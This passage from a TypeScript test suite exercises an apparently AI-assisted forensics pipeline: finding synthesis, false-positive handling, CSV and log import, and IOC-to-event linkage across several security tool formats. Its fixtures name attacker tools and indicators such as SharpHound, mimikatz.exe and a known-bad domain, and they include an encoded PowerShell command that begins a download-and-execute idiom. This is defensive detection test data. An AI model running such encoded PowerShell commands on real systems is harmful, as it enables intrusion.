    const { FalsePositiveStore } = await import("../../src/analysis/falsePositive.js");
    const seeded = emptyState("c1");
    seeded.forensicTimeline.push({
      id: "e1",
      timestamp: "2026-05-20T09:00:00Z",
      description: "SharpHound ran",
      severity: "Medium",
      mitreTechniques: [],
      relatedFindingIds: [],
      sourceScreenshots: [],
    });
    seeded.findings.push({
      id: "f1",
      severity: "High",
      title: "SharpHound AD recon",
      description: "",
      relatedIocs: [],
      mitreTechniques: [],
      sourceScreenshots: [],
      firstSeen: "",
      lastUpdated: "",
      status: "open",
    });
    seeded.keyQuestions.push({
      id: "q_initial_access",
      question: "What was the initial access vector?",
      status: "answered",
      answer: "AD recon via SharpHound",
      pointer: "finding f1",
      relatedFindingIds: ["f1"],
    });
    await stateStore.save(seeded);

    const falsePositiveStore = new FalsePositiveStore(caseStore);
    await falsePositiveStore.save("c1", [
      {
        id: "finding:sharphound ad recon",
        kind: "finding",
        ref: "SharpHound AD recon",
        reason: "authorized-test",
        note: "authorized",
        markedAt: "",
        markedBy: "anonymous",
      },
    ]);

    // A non-compliant model that ignores the instruction and returns no keyQuestions at all —
    // stateMerge falls back to the OLD (stale) keyQuestions array, still citing the dropped finding.
    const pipeline = new AnalysisPipeline({
      provider: new MockProvider(
        "mock",
        JSON.stringify({
          findings: [],
          iocs: [],
          mitreTechniques: [],
          attackerPath: "",
          summary: "s",
          forensicEvents: [],
          threadsOpened: [],
          threadsClosed: [],
          timelineNote: "",
        }),
      ),
      falsePositiveStore,
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });

    const state = await pipeline.synthesize("c1");
    const q = state.keyQuestions.find((k) => k.id === "q_initial_access");
    expect(q!.status).toBe("unknown"); // forced back, not left "answered" on a dead finding
    expect(q!.answer).toBe("");
    expect(q!.relatedFindingIds).toEqual([]);
  });

  it("synthesize resets a LEGACY key question (no relatedFindingIds) that only names the dropped finding in its pointer/answer prose, even when another finding still survives", async () => {
    const { FalsePositiveStore } = await import("../../src/analysis/falsePositive.js");
    const seeded = emptyState("c1");
    // Both Medium severity: this test is about the keyQuestions text-mention fallback, not the
    // Critical/High-severity auto-finding backfill (see backfillHighSeverityFindings).
    seeded.forensicTimeline.push(
      {
        id: "e1",
        timestamp: "2026-05-20T09:00:00Z",
        description: "phishing email opened",
        severity: "Medium",
        mitreTechniques: [],
        relatedFindingIds: [],
        sourceScreenshots: [],
      },
      {
        id: "e2",
        timestamp: "2026-05-20T09:05:00Z",
        description: "SharpHound ran",
        severity: "Medium",
        mitreTechniques: [],
        relatedFindingIds: [],
        sourceScreenshots: [],
      },
    );
    seeded.findings.push(
      {
        id: "f1",
        severity: "Critical",
        title: "Initial Access via Phishing",
        description: "",
        relatedIocs: [],
        mitreTechniques: [],
        sourceScreenshots: [],
        firstSeen: "",
        lastUpdated: "",
        status: "open",
      },
      {
        id: "f2",
        severity: "High",
        title: "SharpHound AD recon",
        description: "",
        relatedIocs: [],
        mitreTechniques: [],
        sourceScreenshots: [],
        firstSeen: "",
        lastUpdated: "",
        status: "open",
      },
    );
    // No relatedFindingIds — this question predates that field, only its prose names the findings.
    seeded.keyQuestions.push({
      id: "q_initial_access",
      question: "What was the initial access vector?",
      status: "answered",
      answer: "Two vectors: phishing (f1) and AD recon (f2).",
      pointer: "Findings f1 and f2",
    });
    await stateStore.save(seeded);

    const falsePositiveStore = new FalsePositiveStore(caseStore);
    await falsePositiveStore.save("c1", [
      {
        id: "finding:sharphound ad recon",
        kind: "finding",
        ref: "SharpHound AD recon",
        reason: "authorized-test",
        note: "authorized",
        markedAt: "",
        markedBy: "anonymous",
      },
    ]);

    let sentPrompt = "";
    const provider = {
      name: "spy",
      model: "mock-model",
      // Non-compliant model: echoes findings/keyQuestions back unchanged, ignoring the reanswer instruction.
      analyze: async (req: { userPrompt: string }) => {
        sentPrompt = req.userPrompt;
        return {
          rawText: JSON.stringify({
            findings: [
              {
                id: "f1",
                severity: "Critical",
                title: "Initial Access via Phishing",
                description: "",
                relatedIocs: [],
                mitreTechniques: [],
                status: "open",
              },
            ],
            iocs: [],
            mitreTechniques: [],
            attackerPath: "",
            summary: "s",
            forensicEvents: [],
            threadsOpened: [],
            threadsClosed: [],
            timelineNote: "",
            keyQuestions: [
              {
                id: "q_initial_access",
                question: "What was the initial access vector?",
                status: "answered",
                answer: "Two vectors: phishing (f1) and AD recon (f2).",
                pointer: "Findings f1 and f2",
              },
            ],
          }),
        };
      },
    };
    const pipeline = new AnalysisPipeline({
      provider,
      falsePositiveStore,
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });

    await pipeline.synthesize("c1");
    expect(sentPrompt).toContain("QUESTIONS TO RE-ANSWER"); // caught via the pointer-text fallback, not relatedFindingIds

    const state = await stateStore.load("c1");
    expect(state.findings.map((f) => f.title)).toEqual(["Initial Access via Phishing"]); // f2 dropped, f1 survives
    const q = state.keyQuestions.find((k) => k.id === "q_initial_access");
    expect(q!.status).toBe("unknown"); // forced back even though f1 (mentioned in the same answer) still exists
    expect(q!.answer).toBe("");
  });

  it("synthesize only sends in-scope events to the model and replaces stale findings", async () => {
    const { ScopeStore } = await import("../../src/analysis/scope.js");
    const seeded = emptyState("c1");
    seeded.forensicTimeline.push(
      {
        id: "old",
        timestamp: "2024-06-01T00:00:00Z",
        description: "ancient event",
        severity: "High",
        mitreTechniques: [],
        relatedFindingIds: [],
        sourceScreenshots: [],
      },
      {
        id: "in",
        timestamp: "2026-01-15T00:00:00Z",
        description: "in-scope event",
        severity: "High",
        mitreTechniques: [],
        relatedFindingIds: [],
        sourceScreenshots: [],
      },
    );
    // A stale finding from a previous (unscoped) run that must be dropped on re-synthesis.
    seeded.findings.push({
      id: "fold",
      severity: "Critical",
      title: "stale",
      description: "",
      relatedIocs: [],
      mitreTechniques: [],
      sourceScreenshots: [],
      firstSeen: "",
      lastUpdated: "",
      status: "open",
    });
    await stateStore.save(seeded);

    const scopeStore = new ScopeStore(caseStore);
    await scopeStore.save("c1", { start: "2026-01-01T00:00:00Z", end: "2026-12-31T00:00:00Z" });

    let sentPrompt = "";
    const provider = {
      name: "spy",
      model: "mock-model",
      analyze: async (req: { userPrompt: string }) => {
        sentPrompt = req.userPrompt;
        return {
          rawText: JSON.stringify({
            findings: [
              {
                id: "f1",
                severity: "High",
                title: "scoped finding",
                description: "x",
                relatedIocs: [],
                mitreTechniques: [],
                status: "open",
                relatedEventIds: ["in"],
              },
            ],
            iocs: [],
            mitreTechniques: [],
            attackerPath: "p",
            summary: "s",
            forensicEvents: [],
            threadsOpened: [],
            threadsClosed: [],
            timelineNote: "",
          }),
        };
      },
    };
    const pipeline = new AnalysisPipeline({
      provider,
      scopeStore,
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });

    const state = await pipeline.synthesize("c1");
    expect(sentPrompt).toContain("in-scope event");
    expect(sentPrompt).not.toContain("ancient event"); // out-of-scope not sent
    expect(state.findings.map((f) => f.title)).toEqual(["scoped finding"]); // stale "fold" replaced
    expect(state.forensicTimeline).toHaveLength(2); // raw events preserved
  });

  it("analyzeCsv extracts forensic events from rows and keeps event ids unique across batches", async () => {
    // Each batch independently emits an event with id "e1"; the import must renumber
    // them so chunked CSVs accumulate instead of overwriting (merge dedupes by id).
    // Each batch returns a DISTINCT event (different time/description) so they are
    // genuinely separate events, not collapsed by duplicate-correlation.
    let call = 0;
    const provider = {
      name: "spy",
      model: "mock-model",
      analyze: async () => {
        call += 1;
        return {
          rawText: JSON.stringify({
            findings: [],
            iocs: [{ id: "i1", type: "process", value: "mimikatz.exe" }],
            mitreTechniques: [],
            threadsOpened: [],
            threadsClosed: [],
            timelineNote: "read rows",
            attackerPath: "",
            summary: "",
            forensicEvents: [
              {
                id: "e1",
                timestamp: `2026-05-20T09:0${call}:00Z`,
                description: `row event ${call}`,
                severity: "High",
                mitreTechniques: [],
                relatedFindingIds: [],
              },
            ],
          }),
        };
      },
    };
    const pipeline = new AnalysisPipeline({
      provider,
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });

    const csv = "Time,Process\n09:00,a.exe\n09:01,b.exe\n09:02,c.exe\n"; // 3 rows
    const durableProgress: number[] = [];
    const state = await pipeline.analyzeCsv("c1", csv, {
      label: "0001_results.csv",
      idPrefix: "m1",
      importedAt: "2026-06-01T00:00:00Z",
      rowsPerBatch: 2,
      onProgress: async (done) => {
        const committed = await stateStore.load("c1");
        durableProgress.push(lastCommittedImportBatch(committed.timeline, "0001_results.csv"));
        expect(durableProgress.at(-1)).toBe(done);
      },
    });

    // 3 rows / 2 per batch = 2 batches → 2 events with distinct ids, both from the CSV.
    expect(state.forensicTimeline).toHaveLength(2);
    expect(new Set(state.forensicTimeline.map((e) => e.id)).size).toBe(2);
    expect(state.forensicTimeline.every((e) => e.sourceScreenshots.includes("0001_results.csv"))).toBe(true);
    expect(durableProgress).toEqual([1, 2]);
  });

  // #739, per EVENT. The model must emit a full timestamp whatever it read, so its output alone
  // cannot say whether the year was recorded or invented — the SOURCE can. A year the file never
  // mentions was invented; a year the file does mention is treated as recorded, so the year-clamp
  // can never rewrite a real RFC 3339 row that happens to be a minority year.
  describe("analyzeCsv year provenance (#739)", () => {
    function pipelineReturning(timestamp: string) {
      return new AnalysisPipeline({
        provider: {
          name: "spy",
          model: "mock-model",
          analyze: async () => ({
            rawText: JSON.stringify({
              findings: [],
              iocs: [],
              mitreTechniques: [],
              threadsOpened: [],
              threadsClosed: [],
              timelineNote: "read rows",
              summary: "",
              forensicEvents: [
                {
                  id: "e1",
                  timestamp,
                  description: "row event",
                  severity: "High",
                  mitreTechniques: [],
                  relatedFindingIds: [],
                },
              ],
            }),
          }),
        },
        stateStore,
        imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
      });
    }

    const opts = { label: "0001_results.csv", idPrefix: "m1", importedAt: "2026-06-01T00:00:00Z" };

    it("marks the year inferred when the source names no year at all", async () => {
      // A bare time column: whatever year comes back was supplied by the model.
      const state = await pipelineReturning("2026-05-20T09:00:00Z").analyzeCsv(
        "c1",
        "Time,Process\n09:00,a.exe\n09:01,b.exe\n",
        opts,
      );
      expect(state.forensicTimeline[0].yearInferred).toBe(true);
    });

    it("leaves an RFC 3339 row recorded, so the clamp can never rewrite it", async () => {
      const state = await pipelineReturning("2025-12-05T03:27:07Z").analyzeCsv(
        "c1",
        "Time,Process\n2025-12-05T03:27:07Z,a.exe\n2025-12-05T03:28:00Z,b.exe\n",
        opts,
      );
      expect(state.forensicTimeline[0].yearInferred).toBeUndefined();
    });

    it("judges each event against the source, not the import as a whole", async () => {
      // The file talks about 2025; an event the model dates to 2026 was not read out of it.
      const state = await pipelineReturning("2026-05-20T09:00:00Z").analyzeCsv(
        "c1",
        "Time,Process\n2025-12-05T03:27:07Z,a.exe\n2025-12-05T03:28:00Z,b.exe\n",
        opts,
      );
      expect(state.forensicTimeline[0].yearInferred).toBe(true);
    });
  });

  it("analyzeCsv re-reads DFIR_AI_CSV_PROMPT_FILE for every batch, not once per import", async () => {
    // DFIR_AI_*_PROMPT_FILE is documented as "re-read on each AI call". A multi-batch import makes
    // one call per batch, so an operator who corrects the prompt file while a long import is
    // running must see the fix take effect on the next batch. Resolving the prompt once up front
    // (the #453 refactor briefly did) pins the whole import to whatever the file said at the start.
    const dir = await mkdtemp(join(tmpdir(), "dfir-csv-prompt-"));
    const promptFile = join(dir, "csv.txt");
    await writeFile(promptFile, "PROMPT VERSION ONE", "utf8");
    process.env.DFIR_AI_CSV_PROMPT_FILE = promptFile;

    const seen: string[] = [];
    const provider: AIProvider = {
      name: "spy",
      model: "mock-model",
      analyze: async (req) => {
        seen.push(req.systemPrompt);
        if (seen.length === 1) await writeFile(promptFile, "PROMPT VERSION TWO", "utf8");
        return {
          rawText: JSON.stringify({
            findings: [],
            iocs: [],
            mitreTechniques: [],
            threadsOpened: [],
            threadsClosed: [],
            timelineNote: "read rows",
            attackerPath: "",
            summary: "",
            forensicEvents: [],
          }),
        };
      },
    };
    const pipeline = new AnalysisPipeline({
      provider,
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });

    try {
      await pipeline.analyzeCsv("c1", "Time,Process\n09:00,a.exe\n09:01,b.exe\n", {
        label: "prompt.csv",
        idPrefix: "p1",
        importedAt: "2026-06-01T00:00:00Z",
        rowsPerBatch: 1,
      });
      expect(seen).toEqual(["PROMPT VERSION ONE", "PROMPT VERSION TWO"].map(withEvidenceRule));
    } finally {
      delete process.env.DFIR_AI_CSV_PROMPT_FILE;
      await rm(dir, { recursive: true, force: true });
    }
  });

  it("analyzeCsv deduplicates an identical event re-imported (e.g. the same file twice)", async () => {
    // The SAME extracted event across two imports must NOT double the timeline.
    const sameEvent = JSON.stringify({
      findings: [],
      iocs: [],
      mitreTechniques: [],
      threadsOpened: [],
      threadsClosed: [],
      timelineNote: "read rows",
      attackerPath: "",
      summary: "",
      forensicEvents: [
        {
          id: "e1",
          timestamp: "2026-05-20T09:00:00Z",
          description: "mimikatz.exe dropped",
          severity: "High",
          mitreTechniques: [],
          relatedFindingIds: [],
        },
      ],
    });
    const pipeline = new AnalysisPipeline({
      provider: new MockProvider("mock", sameEvent),
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });
    const csv = "Time,Process\n09:00,mimikatz.exe\n";
    await pipeline.analyzeCsv("c1", csv, {
      label: "0001_a.csv",
      idPrefix: "m1",
      importedAt: "2026-06-01T00:00:00Z",
    });
    const state = await pipeline.analyzeCsv("c1", csv, {
      label: "0002_a.csv",
      idPrefix: "m2",
      importedAt: "2026-06-01T00:01:00Z",
    });
    expect(state.forensicTimeline).toHaveLength(1); // collapsed, not doubled
    expect(state.forensicTimeline[0].sourceScreenshots).toEqual(
      expect.arrayContaining(["0001_a.csv", "0002_a.csv"]),
    );
  });

  it("synthesize hides client-confirmed legitimate events from the model but preserves them in state", async () => {
    const { FalsePositiveStore, markerId } = await import("../../src/analysis/falsePositive.js");
    const seeded = emptyState("c1");
    seeded.forensicTimeline.push(
      {
        id: "e1",
        timestamp: "2026-05-28T09:00:00Z",
        description: "attacker process create",
        severity: "High",
        mitreTechniques: [],
        relatedFindingIds: [],
        sourceScreenshots: [],
      },
      {
        id: "e2",
        timestamp: "2026-05-28T09:05:00Z",
        description: "client admin maintenance task",
        severity: "Medium",
        mitreTechniques: [],
        relatedFindingIds: [],
        sourceScreenshots: [],
      },
    );
    await stateStore.save(seeded);

    const falsePositiveStore = new FalsePositiveStore(caseStore);
    await falsePositiveStore.save("c1", [
      {
        id: markerId("event", "e2"),
        kind: "event",
        ref: "e2",
        reason: "known-good-tool",
        note: "client's own admin",
        markedAt: "2026-05-28T10:00:00Z",
        markedBy: "anonymous",
        label: "client admin maintenance task",
      },
    ]);

    let sentPrompt = "";
    const provider = {
      name: "spy",
      model: "mock-model",
      analyze: async (req: { userPrompt: string }) => {
        sentPrompt = req.userPrompt;
        return {
          rawText: JSON.stringify({
            findings: [],
            iocs: [],
            mitreTechniques: [],
            attackerPath: "",
            summary: "s",
            forensicEvents: [],
            threadsOpened: [],
            threadsClosed: [],
            timelineNote: "",
          }),
        };
      },
    };
    const pipeline = new AnalysisPipeline({
      provider,
      falsePositiveStore,
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });

    const state = await pipeline.synthesize("c1");
    expect(sentPrompt).toContain("attacker process create"); // legit-untouched event still sent
    expect(sentPrompt).not.toContain("client admin maintenance task"); // legit event excluded from input
    expect(state.forensicTimeline.map((e) => e.id)).toEqual(["e1", "e2"]); // both preserved (reversible)
  });

  it("analyzeLog deduplicates repetitive lines into counted patterns before the AI sees them", async () => {
    // 20 near-identical failed-login lines (only the attempt number/time vary) must
    // collapse into ONE pattern with ×20, so the model is asked to triage 1 pattern,
    // not 20 lines — and the prompt carries the occurrence count.
    let sentPrompt = "";
    const provider = {
      name: "spy",
      model: "mock-model",
      analyze: async (req: { userPrompt: string }) => {
        sentPrompt = req.userPrompt;
        return {
          rawText: JSON.stringify({
            findings: [],
            iocs: [],
            mitreTechniques: [],
            attackerPath: "",
            summary: "",
            threadsOpened: [],
            threadsClosed: [],
            timelineNote: "sshd auth.log",
            forensicEvents: [
              {
                id: "e1",
                timestamp: "2026-05-28T09:00:00Z",
                endTimestamp: "2026-05-28T09:00:19Z",
                count: 20,
                description: "20 failed SSH logins for root from 10.0.0.5",
                severity: "High",
                mitreTechniques: ["T1110"],
                relatedFindingIds: [],
              },
            ],
          }),
        };
      },
    };
    const pipeline = new AnalysisPipeline({
      provider,
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });

    const log =
      Array.from(
        { length: 20 },
        (_, i) =>
          `May 28 09:00:${String(i).padStart(2, "0")} host sshd[${1000 + i}]: Failed password for root from 10.0.0.5`,
      ).join("\n") + "\n";
    const state = await pipeline.analyzeLog("c1", log, {
      label: "0001_auth.log",
      idPrefix: "l1",
      importedAt: "2026-06-01T00:00:00Z",
    });

    expect(sentPrompt).toContain("×20"); // pattern collapsed with its count
    expect(sentPrompt).toContain("20 raw line(s) → 1 pattern(s)");
    // One aggregated event, carrying the count + span, sourced from the log.
    expect(state.forensicTimeline).toHaveLength(1);
    expect(state.forensicTimeline[0].count).toBe(20);
    expect(state.forensicTimeline[0].endTimestamp).toBe("2026-05-28T09:00:19Z");
    expect(state.forensicTimeline[0].sourceScreenshots).toContain("0001_auth.log");
  });

  it("analyzeLog lets the model skip routine noise (empty forensicEvents ⇒ nothing added)", async () => {
    // A pure VPN-rekeying log: the model returns NO events; the timeline stays empty.
    const pipeline = new AnalysisPipeline({
      provider: new MockProvider(
        "mock",
        JSON.stringify({
          findings: [],
          iocs: [],
          mitreTechniques: [],
          threadsOpened: [],
          threadsClosed: [],
          timelineNote: "strongSwan IKE log",
          attackerPath: "",
          summary: "",
          forensicEvents: [],
        }),
      ),
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });
    const log =
      Array.from(
        { length: 50 },
        (_, i) =>
          `2026-05-19T00:00:${String(i % 60).padStart(2, "0")}Z starting keying attempt ${i} for 'S_REF_Ips2office_0'.`,
      ).join("\n") + "\n";
    const state = await pipeline.analyzeLog("c1", log, {
      label: "0002_ipsec.log",
      idPrefix: "l2",
      importedAt: "2026-06-01T00:00:00Z",
    });
    expect(state.forensicTimeline).toHaveLength(0); // noise skipped, timeline not polluted
  });

  it("analyzeLog is a no-op for an empty log file", async () => {
    const pipeline = new AnalysisPipeline({
      provider: new MockProvider("mock", "should not be called"),
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });
    const state = await pipeline.analyzeLog("c1", "\n\n   \n", {
      label: "x.log",
      idPrefix: "l1",
      importedAt: "2026-06-01T00:00:00Z",
    });
    expect(state.forensicTimeline).toHaveLength(0);
  });

  it("analyzeCsv is a no-op for a header-only CSV (no data rows)", async () => {
    const pipeline = new AnalysisPipeline({
      provider: new MockProvider("mock", "should not be called"),
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });
    const state = await pipeline.analyzeCsv("c1", "Time,Process\n", {
      label: "x.csv",
      idPrefix: "m1",
      importedAt: "2026-06-01T00:00:00Z",
    });
    expect(state.forensicTimeline).toHaveLength(0);
  });

  it("synthesize is a no-op when there is no forensic timeline", async () => {
    const pipeline = new AnalysisPipeline({
      provider: new MockProvider("mock", "should not be called"),
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });
    const state = await pipeline.synthesize("c1");
    expect(state.findings).toHaveLength(0);
    expect(state.forensicTimeline).toHaveLength(0);
  });
});

// Authoritative IOC->event linkage (issue: IOC/artifact traceability). importSiem /
// importSecurityOnion / importCombinedLog / importNetwork / importVelociraptor each tag every
// IOC they extract with the aggKey(s) of the row(s) it came from; the pipeline resolves those
// aggKeys against the final case-scoped event ids (assigned only once severity filtering has
// happened) and stamps IOC.extractedFrom, giving each IOC an authoritative link back to its
// source forensic event instead of relying on iocProvenanceChain's approximate matcher.
describe("pipeline import — IOC extractedFrom", () => {
  it("importSiem stamps extractedFrom with the final case-scoped event id", async () => {
    const pipeline = new AnalysisPipeline({
      stateStore,
      imageLoader: async () => ({ base64: "", mimeType: "image/webp" }),
    });
    // A Sysmon Event ID 1 (process creation) record — deterministically maps to one forensic
    // event carrying a SHA256 hash IOC.
    const sysmonProc = {
      "@timestamp": "2026-07-06T09:46:58.001Z",
      log_name: "Microsoft-Windows-Sysmon/Operational",
      computer_name: "WKSTN-1.corp.local",
      event_id: 1,
      level: "Information",
      event_data: {
        UtcTime: "2026-07-06 09:46:58.000",
        Image: "C:\\Windows\\System32\\taskeng.exe",
        CommandLine: "taskeng.exe {GUID}",
        ParentImage: "C:\\Windows\\System32\\svchost.exe",
        ParentCommandLine: "svchost.exe -k netsvcs",
        User: "NT AUTHORITY\\SYSTEM",
        Hashes: "SHA256=425A1A21A4DBC212C3C3DB5F8FECDD6235E7E7FE2FCFCE3AFFE3F9F80AA24A92",
      },
    };
    const state = await pipeline.importSiem("c1", JSON.stringify([sysmonProc]), {
      label: "evtx.json",
      idPrefix: "s1",
      importedAt: "2026-07-06T00:00:00Z",
    });

    const hashIoc = state.iocs.find((i) => i.type === "hash");
    expect(hashIoc?.extractedFrom).toEqual(["s1e1"]);
    expect(state.forensicTimeline.map((e) => e.id)).toContain("s1e1");
  });

  it("importSecurityOnion stamps extractedFrom for a domain IOC", async () => {
    const pipeline = new AnalysisPipeline({
      stateStore,
      imageLoader: async () => ({ base64: "", mimeType: "image/webp" }),
    });
    const row = {
      "@timestamp": "2026-07-06T00:00:00Z",
      "rule.name": "DNS to known-bad domain",
      "event.severity_label": "high",
      "dns.query": "evil.example.com",
      "source.ip": "10.0.0.5",
      "destination.ip": "10.0.0.1",
      "host.name": "WKSTN-1",
    };
    const state = await pipeline.importSecurityOnion("c1", JSON.stringify([row]), {
      label: "so.json",
      idPrefix: "so1",
      importedAt: "2026-07-06T00:00:00Z",
    });

    const domainIoc = state.iocs.find((i) => i.value === "evil.example.com");
    expect(domainIoc?.extractedFrom).toEqual(["so1e1"]);
  });

  it("importSecurityOnion keeps one rule's alerts from two machines apart (#4186)", async () => {
    const pipeline = new AnalysisPipeline({
      stateStore,
      imageLoader: async () => ({ base64: "", mimeType: "image/webp" }),
    });
    const alert = (host: string, src: string) => ({
      "@timestamp": "2026-07-06T00:00:00Z",
      "event.module": "sigma",
      "rule.name": "Invented Remote Logon Rule",
      "event.severity_label": "high",
      "event_data.host.name": host,
      "event_data.source.ip": src,
    });
    const rows = [alert("PC-ALFA", "203.0.113.11"), alert("PC-BRAVO", "203.0.113.12")];
    const state = await pipeline.importSecurityOnion("c1", JSON.stringify(rows), {
      label: "so.json",
      idPrefix: "so1",
      importedAt: "2026-07-06T00:00:00Z",
    });

    expect(state.forensicTimeline.map((e) => e.asset).sort()).toEqual(["PC-ALFA", "PC-BRAVO"]);
    for (const e of state.forensicTimeline) {
      expect(state.iocs.find((i) => i.value === e.srcIp)?.extractedFrom).toEqual([e.id]);
    }
  });

  it("importSecurityOnion keeps two rules on one process apart beside its Sysmon row (#4188)", async () => {
    const pipeline = new AnalysisPipeline({
      stateStore,
      imageLoader: async () => ({ base64: "", mimeType: "image/webp" }),
    });
    const image = "C:\\Tools\\invented.exe";
    const command = "C:\\Tools\\invented.exe -run one";
    const sha256 = "ab".repeat(32);
    const alert = (rule: string) => ({
      "@timestamp": "2026-07-06T00:05:00Z",
      "event.module": "sigma",
      "rule.name": rule,
      "event.severity_label": "high",
      "event_data.@timestamp": "2026-07-06T00:03:10Z",
      "event_data.host.name": "PC-ALFA",
      "event_data.process.executable": image,
      "event_data.process.command_line": command,
      "event_data.process.pid": 4321,
      "event_data.process.hash.sha256": sha256,
    });
    await pipeline.importSecurityOnion(
      "c1",
      JSON.stringify([alert("Invented Rule One"), alert("Invented Rule Two")]),
      { label: "so.json", idPrefix: "so1", importedAt: "2026-07-06T00:00:00Z" },
    );
    const sysmon = {
      event_id: 1,
      log_name: "Microsoft-Windows-Sysmon/Operational",
      computer_name: "PC-ALFA",
      "@timestamp": "2026-07-06T00:03:10Z",
      event_data: {
        Image: image,
        CommandLine: command,
        ProcessId: "4321",
        Hashes: `SHA256=${sha256}`,
      },
    };
    const state = await pipeline.importSiem("c1", JSON.stringify([sysmon]), {
      label: "sysmon.json",
      idPrefix: "sy1",
      importedAt: "2026-07-06T00:00:00Z",
    });

    const texts = state.forensicTimeline.map((e) => e.description);
    expect(texts).toHaveLength(3);
    expect(texts.filter((t) => t.includes("Invented Rule One"))).toHaveLength(1);
    expect(texts.filter((t) => t.includes("Invented Rule Two"))).toHaveLength(1);
  });

  it("two Velociraptor Sigma rules on one process stay named beside its Sysmon row (#4196)", async () => {
    const pipeline = new AnalysisPipeline({
      stateStore,
      imageLoader: async () => ({ base64: "", mimeType: "image/webp" }),
    });
    const event = {
      Image: "C:\\Tools\\invented.exe",
      CommandLine: "invented.exe -run one",
      ProcessId: "4321",
    };
    const channel = "Microsoft-Windows-Sysmon/Operational";
    const time = "2026-07-06T00:03:10Z";
    const hit = (title: string) => ({
      Rule: { Title: title, Level: "medium" },
      System: {
        EventID: { Value: 1 },
        Channel: channel,
        Computer: "PC-ALFA",
        TimeCreated: { SystemTime: Date.parse(time) / 1000 },
      },
      EventData: event,
      _Source: "Windows.Sigma.Base",
    });
    const sigma = JSON.stringify([hit("Invented Rule One"), hit("Invented Rule Two")]);
    const sysmon = {
      event_id: 1,
      log_name: channel,
      computer_name: "PC-ALFA",
      "@timestamp": time,
      event_data: event,
    };
    const meta = (label: string, idPrefix: string) => ({ label, idPrefix, importedAt: time });
    await pipeline.importVelociraptor("c1", sigma, meta("sigma.json", "v1"));
    const joined = await pipeline.importSiem("c1", JSON.stringify([sysmon]), meta("sysmon.json", "sy1"));
    const again = await pipeline.importVelociraptor("c1", sigma, meta("sigma-2.json", "v2"));
    for (const state of [joined, again]) {
      expect(state.forensicTimeline).toHaveLength(1);
      const text = state.forensicTimeline[0].description;
      expect(text.split("Invented Rule One")).toHaveLength(2);
      expect(text.split("Invented Rule Two")).toHaveLength(2);
    }
  });

  it("two SO-CRATES Sigma rules stay named when a CrowdStrike row of the same grade is shown (#4249)", async () => {
    const pipeline = new AnalysisPipeline({
      stateStore,
      imageLoader: async () => ({ base64: "", mimeType: "image/webp" }),
    });
    const time = "2026-07-06T00:03:10.000Z";
    const command = "powershell.exe -nop -enc SQBFAFgAIAAoAE4AZQB3AA==";
    const alert = (title: string) => ({
      timestamp: time,
      rule_title: title,
      rule_id: title,
      level: "medium",
      severity: "medium",
      logsource: "windows/process_creation",
      original_log: JSON.stringify({
        EventID: 1,
        Channel: "Microsoft-Windows-Sysmon/Operational",
        Computer: "PC-ALFA",
        SystemTime: time,
        Image: "C:\\Tools\\powershell.exe",
        CommandLine: command,
        ProcessId: "4321",
      }),
    });
    const sigma = JSON.stringify([alert("HackTool - Invented One"), alert("HackTool - Invented Two")]);
    const falcon = JSON.stringify({
      "#event_simpleName": "ProcessRollup2",
      aid: "0123456789abcdef0123456789abcdef",
      ComputerName: "PC-ALFA",
      ContextTimeStamp: String(Date.parse(time) / 1000),
      ImageFileName: "C:\\Tools\\powershell.exe", // spelled as in the alert, so that the rows join
      CommandLine: command,
      RawProcessId: "4321",
    });
    const meta = (label: string, idPrefix: string) => ({ label, idPrefix, importedAt: time });
    await pipeline.importSocrates("c1", sigma, meta("sigma.json", "s1"));
    const joined = await pipeline.importCrowdstrike("c1", falcon, meta("falcon.json", "f1"));
    const again = await pipeline.importSocrates("c1", sigma, meta("sigma-2.json", "s2"));
    for (const state of [joined, again]) {
      expect(state.forensicTimeline).toHaveLength(1);
      const text = state.forensicTimeline[0].description;
      expect(text).toMatch(/^CrowdStrike/);
      expect(text.split("[also matched rule: HackTool — Invented One]")).toHaveLength(2);
      expect(text.split("[also matched rule: HackTool — Invented Two]")).toHaveLength(2);
    }
  });

  it("Chainsaw rows from Velociraptor with a dash in the rule name do not double on a second import (#4249)", async () => {
    const pipeline = new AnalysisPipeline({
      stateStore,
      imageLoader: async () => ({ base64: "", mimeType: "image/webp" }),
    });
    const hit = (rule: string, pid: string) => ({
      "Rule Group": "Sigma",
      Detection: rule,
      Severity: "high",
      EventTime: "2026-07-06T00:03:10Z",
      Computer: "PC-ALFA",
      Channel: "Microsoft-Windows-Sysmon/Operational",
      EventID: 1,
      EventData: { Image: `C:\\Tools\\${pid}.exe`, CommandLine: `${pid}.exe -run`, ProcessId: pid },
      _Source: "Windows.EventLogs.Chainsaw",
    });
    const rows = JSON.stringify([
      hit("HackTool - Invented One", "4321"),
      hit("HackTool - Invented Two", "4322"),
    ]);
    const meta = (idPrefix: string) => ({
      label: "chainsaw.json",
      idPrefix,
      importedAt: "2026-07-06T00:00:00Z",
    });
    const first = await pipeline.importVelociraptor("c1", rows, meta("v1"));
    expect(first.forensicTimeline).toHaveLength(2);
    const second = await pipeline.importVelociraptor("c1", rows, meta("v2"));
    expect(second.forensicTimeline).toHaveLength(2);
  });
});

// Captures every request so a test can assert on what actually reached the model. MockProvider
// returns one canned string and records nothing, so it cannot serve these.
class RecordingProvider implements AIProvider {
  readonly name = "recording";
  readonly model = "mock-model";
  readonly requests: AnalyzeRequest[] = [];
  constructor(private readonly canned: string) {}
  async analyze(req: AnalyzeRequest): Promise<AnalyzeResult> {
    this.requests.push(req);
    return { rawText: this.canned };
  }
}

const EMPTY_DELTA = JSON.stringify({
  findings: [],
  iocs: [],
  mitreTechniques: [],
